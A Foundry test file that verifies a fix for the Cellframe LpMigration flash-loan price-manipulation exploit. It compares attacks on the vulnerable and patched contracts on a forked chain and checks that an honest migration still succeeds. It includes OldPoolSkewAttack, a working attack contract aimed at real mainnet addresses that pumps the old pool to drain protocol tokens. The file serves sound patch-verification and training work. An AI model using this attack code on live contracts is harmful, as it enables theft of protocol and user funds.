// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./Cellframe_exp.sol";

// Patch verification for the Cellframe LpMigration exploit (June 2023).
//
// The fix (patch/fix.diff): migrate() reads blockTimestampLast of BOTH pools it
// prices from (the old pool, before removeLiquidity updates it, and the new
// pool) and reverts when either is the current block. A flash-loan swap can no
// longer inflate the WBNB that old LP redeems (old pool) or the cell/eth ratio
// that sizes the protocol's new-CELL deposit (new pool).
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/LpMigration.sol) compiled with the on-chain contract's compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-Cellframe_exp -vv

contract CellframePatchTest is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant OLD_CELL = IERC20(0xf3E1449DDB6b218dA2C9463D4594CEccC8934346);
    IERC20 constant NEW_CELL = IERC20(0xd98438889Ae7364c7E2A3540547Fad042FB24642);
    Uni_Pair_V2 constant LP_OLD = Uni_Pair_V2(0x06155034f71811fe0D6568eA8bdF6EC12d04Bed2);
    Uni_Pair_V2 constant LP_NEW = Uni_Pair_V2(0x1c15f4E3fd885a34660829aE692918b4b9C1803d);
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ILpMigration constant MIGRATION = ILpMigration(0xB4E47c13dB187D54839cd1E08422Af57E5348fc1);
    address constant MARKETING = 0xC3b8A652e59d59A71b00808c1FB2432857080Ab8;

    string constant PATCHED_RUNTIME = "patch/runtime/0xb4e47c13db187d54839cd1e08422af57e5348fc1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_708_273);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(MIGRATION), code);
    }

    /// Control: the unpatched contract pays the same attack (WBNB profit, protocol CELL spent).
    function test_vulnerable_attackProfits() public {
        uint256 cellBefore = NEW_CELL.balanceOf(address(MIGRATION));
        ContractTest attacker = new ContractTest();
        attacker.testExploit();
        uint256 wbnbAfter = WBNB.balanceOf(address(attacker));
        uint256 cellSpent = cellBefore - NEW_CELL.balanceOf(address(MIGRATION));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", wbnbAfter, 18);
        emit log_named_decimal_uint("vulnerable: migration CELL spent", cellSpent, 18);
        assertGt(wbnbAfter, 200 ether, "vulnerable attack should profit");
        assertGt(cellSpent, 0, "migration CELL should be spent");
    }

    /// The same attack reverts on the patched contract. The migration inventory and the pool stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cellBefore = NEW_CELL.balanceOf(address(MIGRATION));
        uint256 marketingBefore = OLD_CELL.balanceOf(MARKETING);
        (uint112 reserveWbnb, uint112 reserveCell, uint32 updatedAt) = LP_NEW.getReserves();
        (uint112 oldReserve0, uint112 oldReserve1, uint32 oldUpdatedAt) = LP_OLD.getReserves();
        // Neither pool has traded in this block before the attack, so the
        // revert below comes from the attack's own swaps.
        assertLt(updatedAt, block.timestamp, "new pool settled before the attack");
        assertLt(oldUpdatedAt, block.timestamp, "old pool settled before the attack");
        ContractTest attacker = new ContractTest();
        vm.expectRevert(bytes("reserves updated this block"));
        attacker.testExploit();
        assertEq(NEW_CELL.balanceOf(address(MIGRATION)), cellBefore, "migration CELL unchanged");
        assertEq(OLD_CELL.balanceOf(MARKETING), marketingBefore, "marketing old CELL unchanged");
        (uint112 reserveWbnbAfter, uint112 reserveCellAfter,) = LP_NEW.getReserves();
        assertEq(reserveWbnbAfter, reserveWbnb, "new pool WBNB reserve unchanged");
        assertEq(reserveCellAfter, reserveCell, "new pool CELL reserve unchanged");
        (uint112 oldReserve0After, uint112 oldReserve1After,) = LP_OLD.getReserves();
        assertEq(oldReserve0After, oldReserve0, "old pool reserve0 unchanged");
        assertEq(oldReserve1After, oldReserve1, "old pool reserve1 unchanged");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker holds no WBNB");
        emit log_named_decimal_uint("patched: migration CELL kept", cellBefore, 18);
        emit log_named_decimal_uint("patched: pool WBNB kept", reserveWbnb, 18);
        emit log_named_decimal_uint("patched: pool CELL kept", reserveCell, 18);
    }

    /// An honest holder can still migrate old LP in a block where neither pool has traded yet.
    function test_patched_honestMigrationMintsLp() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 1 ether);

        vm.startPrank(alice);
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(OLD_CELL);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            0.5 ether, 0, path, alice, block.timestamp + 100
        );
        OLD_CELL.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(
            address(OLD_CELL),
            address(WBNB),
            OLD_CELL.balanceOf(alice),
            WBNB.balanceOf(alice),
            0,
            0,
            alice,
            block.timestamp + 100
        );
        uint256 oldLp = LP_OLD.balanceOf(alice);
        assertGt(oldLp, 0, "alice holds old LP");
        LP_OLD.approve(address(MIGRATION), oldLp);
        vm.stopPrank();

        // Alice built her old LP in an earlier block; she migrates in the next one.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        (uint112 reserveWbnb, uint112 reserveCell,) = LP_NEW.getReserves();
        vm.startPrank(alice);

        uint256 cellBefore = NEW_CELL.balanceOf(address(MIGRATION));
        uint256 newLpBefore = LP_NEW.balanceOf(alice);
        uint256 marketingBefore = OLD_CELL.balanceOf(MARKETING);
        MIGRATION.migrate(oldLp);
        vm.stopPrank();

        uint256 minted = LP_NEW.balanceOf(alice) - newLpBefore;
        uint256 cellSpent = cellBefore - NEW_CELL.balanceOf(address(MIGRATION));
        uint256 oldToMarketing = OLD_CELL.balanceOf(MARKETING) - marketingBefore;
        emit log_named_decimal_uint("honest: new LP minted", minted, 18);
        emit log_named_decimal_uint("honest: CELL spent", cellSpent, 18);
        emit log_named_decimal_uint("honest: old CELL to marketing", oldToMarketing, 18);

        assertGt(minted, 0, "alice receives new LP");
        assertGt(cellSpent, 0, "protocol pairs new CELL");
        assertGt(oldToMarketing, 0, "old CELL goes to marketing");
        // Fork spot is about 1,324 new CELL per WBNB. Alice redeems well under 1 WBNB.
        // The attack's ratio (~66,966) would spend many times this cap.
        uint256 oneWbnbOfSpot = uint256(reserveCell) * 1 ether / uint256(reserveWbnb);
        assertLt(cellSpent, oneWbnbOfSpot, "CELL spend stays inside the unmanipulated spot");
    }

    /// Old LP for the old-pool-only attack, built in an earlier block (not part of the attack).
    function _prepareOldPoolSkew() internal returns (OldPoolSkewAttack attack) {
        attack = new OldPoolSkewAttack();
        deal(address(WBNB), address(attack), 3 ether);
        attack.prepare();
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        // 900 WBNB stands in for the flash loan the real attack took from DODO: it is
        // spent and paid back inside the one attack() call.
        deal(address(WBNB), address(attack), 900 ether);
    }

    /// Control for the second price source: pump only the OLD pool and leave the new pool
    /// untouched. The original code still pays the pumped WBNB with the protocol's new CELL.
    function test_vulnerable_oldPoolSkewDrains() public {
        OldPoolSkewAttack attack = _prepareOldPoolSkew();
        uint256 cellBefore = NEW_CELL.balanceOf(address(MIGRATION));
        uint256 wbnbBefore = WBNB.balanceOf(address(attack));
        attack.attack(900 ether);
        uint256 cellSpent = cellBefore - NEW_CELL.balanceOf(address(MIGRATION));
        uint256 wbnbAfter = WBNB.balanceOf(address(attack));
        emit log_named_decimal_uint("old-pool skew: migration CELL spent", cellSpent, 18);
        emit log_named_decimal_uint("old-pool skew: attacker WBNB profit", wbnbAfter - wbnbBefore, 18);
        // The new pool had not traded in this block when migrate() read it, so a
        // new-pool-only freshness check would have let this through.
        assertLt(attack.newPoolUpdatedAtBeforeMigrate(), block.timestamp, "new pool untouched before migrate");
        assertGt(cellSpent, 0, "migration CELL spent");
        // Profit beyond the 3 WBNB the old LP cost in the earlier block.
        assertGt(wbnbAfter, wbnbBefore + 3 ether, "old-pool-only skew is profitable");
    }

    /// The old-pool-only skew reverts on the patched contract: migrate() sees the old pool traded this block.
    function test_patched_oldPoolSkewBlocked() public {
        _applyPatch();
        OldPoolSkewAttack attack = _prepareOldPoolSkew();
        uint256 cellBefore = NEW_CELL.balanceOf(address(MIGRATION));
        uint256 wbnbBefore = WBNB.balanceOf(address(attack));
        (, , uint32 newUpdatedAt) = LP_NEW.getReserves();
        assertLt(newUpdatedAt, block.timestamp, "new pool untouched in this block");
        vm.expectRevert(bytes("reserves updated this block"));
        attack.attack(900 ether);
        assertEq(NEW_CELL.balanceOf(address(MIGRATION)), cellBefore, "migration CELL unchanged");
        assertEq(WBNB.balanceOf(address(attack)), wbnbBefore, "attacker WBNB unchanged");
    }
}

/// Pumps only the old CELL/WBNB pool, migrates, and unwinds, all in one call.
contract OldPoolSkewAttack {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant OLD_CELL = IERC20(0xf3E1449DDB6b218dA2C9463D4594CEccC8934346);
    IERC20 constant NEW_CELL = IERC20(0xd98438889Ae7364c7E2A3540547Fad042FB24642);
    Uni_Pair_V2 constant LP_OLD = Uni_Pair_V2(0x06155034f71811fe0D6568eA8bdF6EC12d04Bed2);
    Uni_Pair_V2 constant LP_NEW = Uni_Pair_V2(0x1c15f4E3fd885a34660829aE692918b4b9C1803d);
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ILpMigration constant MIGRATION = ILpMigration(0xB4E47c13dB187D54839cd1E08422Af57E5348fc1);

    uint32 public newPoolUpdatedAtBeforeMigrate;

    function prepare() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        OLD_CELL.approve(address(ROUTER), type(uint256).max);
        NEW_CELL.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB), address(OLD_CELL), WBNB.balanceOf(address(this)) / 2);
        ROUTER.addLiquidity(
            address(OLD_CELL), address(WBNB), OLD_CELL.balanceOf(address(this)), WBNB.balanceOf(address(this)),
            0, 0, address(this), block.timestamp
        );
    }

    function attack(uint256 pump) external {
        // 1. Pump the old pool: WBNB in, old CELL out. The new pool is not touched.
        _swap(address(WBNB), address(OLD_CELL), pump);
        // 2. Migrate all old LP: it now redeems a large share of the pumped WBNB.
        uint256 lp = LP_OLD.balanceOf(address(this));
        LP_OLD.approve(address(MIGRATION), lp);
        (, , newPoolUpdatedAtBeforeMigrate) = LP_NEW.getReserves();
        MIGRATION.migrate(lp);
        // 3. Unwind: burn the new LP, sell its new CELL, sell the pump's old CELL back.
        LP_NEW.transfer(address(LP_NEW), LP_NEW.balanceOf(address(this)));
        LP_NEW.burn(address(this));
        _swap(address(NEW_CELL), address(WBNB), NEW_CELL.balanceOf(address(this)));
        _swap(address(OLD_CELL), address(WBNB), OLD_CELL.balanceOf(address(this)));
    }

    function _swap(address from, address to, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}
